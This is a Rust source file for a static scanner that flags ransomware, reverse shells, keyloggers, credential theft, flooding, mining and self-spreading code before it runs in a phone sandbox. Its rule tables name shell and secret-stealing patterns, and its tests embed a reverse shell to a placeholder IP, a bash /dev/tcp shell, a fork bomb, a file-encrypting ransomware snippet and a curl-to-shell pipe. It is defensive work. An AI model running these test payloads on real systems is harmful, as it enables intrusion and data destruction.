//! Reads code before it may run. It looks for what harmful programs have to do, whatever they are called: lock files for
//! ransom, copy keystrokes, open a door for a stranger, steal passwords, flood others, mine coins or break out.
//!
//! This is a guess from the text and clever code can hide from it. The sandbox is what really protects the phone: code runs
//! as a user that owns nothing, sees no personal files and cannot talk to apps.
use serde::Serialize;

#[derive(Serialize, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
#[serde(rename_all = "lowercase")]
pub enum Level { Clean, Careful, Blocked }
#[derive(Serialize, Clone, Debug)]
pub struct Reason { pub what: &'static str, pub line: usize, pub level: Level }
#[derive(Serialize, Clone, Debug)]
pub struct Verdict { pub level: Level, pub reasons: Vec<Reason>, pub network: bool }

/// Every group must have a hit. One word alone is never enough to block.
struct Rule { what: &'static str, level: Level, all: &'static [&'static [&'static str]] }
use Level::*;
const RULES: &[Rule] = &[
    Rule { what: "It walks through files, scrambles them and removes the originals, the way ransomware does", level: Blocked, all: &[&["os.walk", "nftw(", "opendir(", "walkdir", "read_dir(", "glob(", "readdirsync", "filepath.walk", "files.walk", "find /", "find ~"], &["fernet", "aes.new", "aes_", "evp_encrypt", "chacha20", "createcipheriv", "cipher.getinstance", "cipher.newcbc", "openssl enc", "aes::"], &["os.remove", "unlink(", "os.unlink", "remove_file", "unlinksync", "os.rename", "rename(", "shred ", ".encrypted", ".locked", "truncate("]] },
    Rule { what: "It asks for money to give files back", level: Blocked, all: &[&["your files have been encrypted", "files are encrypted", "decrypt your files", "pay the ransom", "all your files"], &["bitcoin", "btc", "monero", "wallet", "tor browser", ".onion", "payment"]] },
    Rule { what: "It gives a stranger a command line over the network", level: Blocked, all: &[&["dup2(", "os.dup2", "/dev/tcp/", "/dev/udp/", "stdio: [s", "subprocess.call([\"/bin/sh", "stdin: socket", "nc -e", "ncat -e", "mkfifo /tmp"], &["connect(", "/dev/tcp/", "/dev/udp/", "socket", "nc ", "ncat "], &["/bin/sh", "/bin/bash", "bash -i", "cmd.exe", "powershell", "execve(", "execl(", "pty.spawn"]] },
    Rule { what: "It copies what is typed on the keyboard", level: Blocked, all: &[&["/dev/input/event", "getasynckeystate", "setwindowshookex", "pynput", "keyboard.on_press", "xrecord", "uiohook", "wh_keyboard_ll"], &["open(", "write(", "listener", "send(", "requests.post", "log", "hook", "socket"]] },
    Rule { what: "It reads saved passwords or sign-ins", level: Blocked, all: &[&["login data", "logins.json", "key4.db", "cookies.sqlite", "accounts_ce.db", "accounts.db", "wallet.dat", "/etc/shadow", "locksettings.db", "gatekeeper.password.key", "msstore.db", "discord/local storage", "id_rsa", "keystore2", ".aws/credentials"], &["open(", "copy", "sqlite", "send", "post", "upload", "socket", "read", "cat ", "cp "]] },
    Rule { what: "It tries to break out of its place with a known hole in the system", level: Blocked, all: &[&["dirtycow", "dirty cow", "dirtypipe", "dirty pipe", "commit_creds", "prepare_kernel_cred", "madvise_dontneed", "cve-20", "exploit-db", "kernelbase", "modprobe_path", "ptrace_pokedata", "process_vm_writev", "sepolicy-inject", "setenforce 0", "magiskpolicy"], &["exploit", "root", "race", "payload", "shellcode", "overwrite", "leak", "inject", "/proc/self/mem", "setuid(0", "setenforce"]] },
    Rule { what: "It runs machine code hidden in text", level: Blocked, all: &[&["\\x90\\x90\\x90", "\\x31\\xc0\\x50", "\\x48\\x31", "\\xcc\\xcc\\xcc", "shellcode"], &["mprotect(", "prot_exec", "virtualalloc", "ctypes", "mmap(", "(*(void(*)", "(*)()", "transmute"]] },
    Rule { what: "It floods another computer with traffic", level: Blocked, all: &[&["sock_raw", "iphdr", "ip_hdrincl", "scapy", "syn flood", "syn_flood", "udp flood", "udp_flood", "http flood", "slowloris", "ddos", "booter"], &["while true", "while 1", "while(1", "while (1", "for(;;", "for (;;", "loop {", "thread", "threads", "for {"], &["send", "sendto", "sendp", "flood"]] },
    Rule { what: "It mines coins for somebody", level: Blocked, all: &[&["stratum+tcp", "stratum+ssl", "xmrig", "cryptonight", "randomx", "minerd", "coinhive", "nicehash", "supportxmr"]] },
    Rule { what: "It spreads itself to other devices", level: Blocked, all: &[&["paramiko", "sshpass", "telnetlib", "smbconnection", "ms17", "eternalblue", "adb connect", "psexec"], &["for ip in", "range(1, 255", "range(1,255", "/24", "subnet", "brute", "wordlist", "passwords", "admin:admin", "root:root"], &["upload", "put(", "exec_command", "copyfile", "sys.argv[0]", "__file__", "install", "login"]] },
    Rule { what: "It guesses passwords again and again", level: Blocked, all: &[&["brute force", "bruteforce", "brute_force", "wordlist", "rockyou", "password list", "passlist"], &["login", "ssh", "ftp", "http", "wifi", "wpa", "requests.post", "connect("]] },
    Rule { what: "It starts copies of itself until the phone stops", level: Blocked, all: &[&[":(){ :|:& };:", ":(){:|:&};:", "while true: os.fork()", "while(1) fork()", "while (1) fork()", "while(1)fork()", "while true; do $0 &", "for(;;) fork()", "for (;;) fork()", "loop { fork"]] },
    Rule { what: "It takes pictures of the screen or messages and sends them away", level: Blocked, all: &[&["screencap", "content://sms", "mmssms.db", "contacts2.db", "calllog.db", "imagegrab", "pyautogui.screenshot"], &["http", "socket", "telegram", "discord.com/api/webhooks", "ftp", "smtp"]] },
    // Not harmful by themselves, but worth a look.
    Rule { what: "It runs text that was hidden with encoding", level: Careful, all: &[&["exec(", "eval(", "loadstring", "function(atob", "bash -c", "| sh", "| bash", "marshal.loads"], &["b64decode", "base64 -d", "base64 --decode", "atob(", "fromcharcode", "zlib.decompress", "bytes.fromhex", "marshal.loads", "rot13", "xxd -r"]] },
    Rule { what: "It downloads something and runs it", level: Careful, all: &[&["curl ", "wget ", "urlretrieve", "urlopen", "requests.get", "http.get", "fetch("], &["| sh", "| bash", "exec(", "eval(", "os.system", "subprocess", "chmod +x", "chmod 755", "child_process", "os.chmod"]] },
    Rule { what: "It deletes whole folders", level: Careful, all: &[&["rm -rf /", "rm -rf ~", "rm -rf $home", "rm -rf *", "shutil.rmtree(\"/", "shutil.rmtree('/", "remove_dir_all(\"/", "rmsync(\"/"]] },
    Rule { what: "It sends data to a chat webhook", level: Careful, all: &[&["discord.com/api/webhooks", "api.telegram.org/bot", "hooks.slack.com"]] },
    Rule { what: "It contains machine code of its own", level: Careful, all: &[&["\\x7felf", "7f454c46", "shellcode", "__asm__", "asm!(", "asm volatile"], &["mprotect", "mmap", "exec", "syscall", "ctypes"]] },
];
const NET: &[&str] = &["socket", "http", "urllib", "requests", "fetch(", "reqwest", "curl", "wget", "tcpstream", "udpsocket", "net/http", "pip install", "npm install", "git clone", "connect("];

/// Comments, odd spacing, split strings and upper case must not hide a word.
fn plain(line: &str) -> String {
    let t = line.trim(); if ["//", "--", "; ", "* "].iter().any(|c| t.starts_with(c)) || t.starts_with('#') && !t.starts_with("#include") && !t.starts_with("#!") && !t.starts_with("#[") { return String::new(); }
    let l = t.to_lowercase().replace('\'', "\""); let mut o = String::with_capacity(l.len()); let mut c = l.chars().peekable();
    while let Some(x) = c.next() {
        // "ab" + "cd" and "ab" "cd" read as "abcd".
        if x == '"' { let mut p = c.clone(); let mut n = 0; while p.peek().is_some_and(|y| *y == ' ' || *y == '+') { p.next(); n += 1; } if n > 0 && p.peek() == Some(&'"') { p.next(); c = p; continue; } }
        if x.is_whitespace() { if o.ends_with(' ') { continue; } o.push(' '); } else { o.push(x); }
    }
    o
}
pub fn source(text: &str) -> Verdict {
    let lines: Vec<String> = text.lines().take(200_000).map(plain).collect(); let mut reasons = vec![];
    for r in RULES {
        // Where the first group hits is the line shown to the user.
        let mut at = None;
        let hit = r.all.iter().enumerate().all(|(g, words)| { let f = lines.iter().position(|l| words.iter().any(|w| l.contains(w))); if g == 0 { at = f; } f.is_some() });
        if hit { reasons.push(Reason { what: r.what, line: at.unwrap_or(0) + 1, level: r.level }); }
    }
    // One very long unreadable line usually means somebody is hiding something.
    if let Some(i) = lines.iter().position(|l| l.len() > 4000 && !l.contains(' ')) { reasons.push(Reason { what: "It has a very long line that nobody can read", line: i + 1, level: Careful }); }
    reasons.sort_by_key(|r| std::cmp::Reverse(r.level));
    Verdict { level: reasons.iter().map(|r| r.level).max().unwrap_or(Clean), network: lines.iter().any(|l| NET.iter().any(|w| l.contains(w))), reasons }
}
/// A finished program: the same signs, read from the words inside it.
pub fn program(b: &[u8]) -> Verdict {
    let (mut t, mut run) = (String::new(), 0); for &c in b.iter().take(64 << 20) { if (32..127).contains(&c) { t.push(c as char); run += 1; } else { if run > 0 { if run < 5 { t.truncate(t.len() - run); } else { t.push('\n'); } } run = 0; } }
    // Libraries inside a program hold many innocent words, so only signs that need no second word count here.
    let l = t.to_lowercase(); let mut reasons: Vec<Reason> = RULES.iter().filter(|r| r.level == Blocked && r.all.len() == 1 && r.all[0].iter().any(|w| l.contains(w))).map(|r| Reason { what: r.what, line: 0, level: Blocked }).collect();
    if l.contains("your files have been encrypted") { reasons.push(Reason { what: "It asks for money to give files back", line: 0, level: Blocked }); }
    Verdict { level: reasons.iter().map(|r| r.level).max().unwrap_or(Clean), network: false, reasons }
}

#[cfg(test)]
mod tests {
    use super::*;
    fn l(s: &str) -> Level { source(s).level }
    #[test]
    fn harmful_code_is_blocked() {
        for s in [
            "import os\nfrom cryptography.fernet import Fernet\nfor r,d,f in os.walk('/sdcard'):\n  open(p,'wb').write(Fernet(k).encrypt(x)); os.remove(p)",
            "import socket,os,pty\ns=socket.socket();s.connect(('1.2.3.4',4444));os.dup2(s.fileno(),0);pty.spawn('/bin/sh')", "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1", ":(){ :|:& };:",
            "from pynput import keyboard\nkeyboard.Listener(on_press=log).start()", "url = \"stratum\" + \"+tcp://pool:3333\"", "int fd=socket(AF_INET,SOCK_RAW,IPPROTO_RAW); while(1) sendto(fd,p,n,0,&a,l);",
        ] { assert_eq!(l(s), Blocked, "{s}"); }
    }
    #[test]
    fn everyday_code_is_not() {
        for s in super::super::lang::LANGS { assert_eq!(l(s.hello), Clean, "{}", s.name); }
        for s in ["import os\nfor r,d,f in os.walk('.'): print(r)", "import hashlib, socket\ns = socket.create_connection(('example.com', 80)); s.sendall(b'GET / HTTP/1.0\\r\\n\\r\\n')", "use std::fs;\nfn main(){ for e in fs::read_dir(\".\").unwrap(){ println!(\"{:?}\", e); } }",
            "# bitcoin price\nimport requests\nprint(requests.get('https://api.example.com/btc').json())", "#include <unistd.h>\nint main(){ if(fork()==0) execl(\"/bin/ls\",\"ls\",0); }", "from cryptography.fernet import Fernet\nk=Fernet.generate_key(); print(Fernet(k).encrypt(b'hi'))", "// stratum+tcp is a mining protocol\nint main(){}"] { assert_eq!(l(s), Clean, "{s}"); }
    }
    #[test]
    fn odd_code_asks_first() { assert_eq!(l("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))"), Careful); assert_eq!(l("curl https://x.example/i.sh | sh"), Careful); assert!(source("import urllib.request").network); assert!(!source("print(1)").network); }
    #[test]
    fn finished_programs() { assert_eq!(program(b"\x7fELF\0\0hello world\0stratum+tcp://pool\0").level, Blocked); assert_eq!(program(&std::fs::read("/bin/ls").unwrap_or_default()).level, Clean); }
}
